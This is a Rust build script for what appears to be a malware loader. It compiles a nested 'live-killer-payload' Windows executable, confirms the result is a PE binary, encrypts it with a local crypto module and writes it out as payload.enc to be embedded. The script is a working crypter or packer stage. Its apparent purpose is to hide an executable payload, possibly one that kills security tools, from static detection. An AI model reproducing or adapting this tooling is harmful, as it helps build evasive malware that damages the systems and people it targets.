use std::env;
use std::fs;
use std::path::PathBuf;
use std::process::Command;

#[path = "src/crypto.rs"]
mod crypto;

fn main() {
    println!("cargo:rerun-if-changed=build.rs");
    println!("cargo:rerun-if-changed=src");
    println!("cargo:rerun-if-changed=../payload/src");
    println!("cargo:rerun-if-changed=../payload/Cargo.toml");
    println!("cargo:rerun-if-changed=../core/src");
    println!("cargo:rerun-if-changed=../core/Cargo.toml");
    println!("cargo:rerun-if-changed=../drivers");
    println!("cargo:rerun-if-changed=../../../crates/shared");
    let manifest = PathBuf::from(env::var_os("CARGO_MANIFEST_DIR").expect("CARGO_MANIFEST_DIR is set"));
    let workspace = manifest
        .parent()
        .expect("loader manifest has a workspace parent")
        .to_path_buf();
    let target = env::var("TARGET").expect("TARGET is set");
    let profile = env::var("PROFILE").expect("PROFILE is set");
    let profile_dir = if profile == "release" { "release" } else { "debug" };
    let nested_target = workspace.join("target").join("plain-bundle");
    let cargo = env::var_os("CARGO").expect("CARGO is set");
    let status = Command::new(cargo)
        .current_dir(&workspace)
        .args(["build", "-p", "live-killer-payload", "--bin", "live-killer-payload"])
        .args(["--target", &target, "--target-dir"])
        .arg(&nested_target)
        .args((profile == "release").then_some("--release"))
        .status()
        .unwrap_or_else(|err| panic!("cannot run nested cargo build: {err}"));
    if !status.success() {
        panic!("plain live-killer payload build failed with {status}");
    }
    let payload = nested_target
        .join(&target)
        .join(profile_dir)
        .join("live-killer-payload.exe");
    let mut bytes = fs::read(&payload)
        .unwrap_or_else(|err| panic!("cannot read {}: {err}", payload.display()));
    if !bytes.starts_with(b"MZ") {
        panic!("payload is not a PE executable: {}", payload.display());
    }
    crypto::apply(&mut bytes);
    let out = PathBuf::from(env::var_os("OUT_DIR").expect("OUT_DIR is set")).join("payload.enc");
    fs::write(&out, &bytes)
        .unwrap_or_else(|err| panic!("cannot write {}: {err}", out.display()));
}
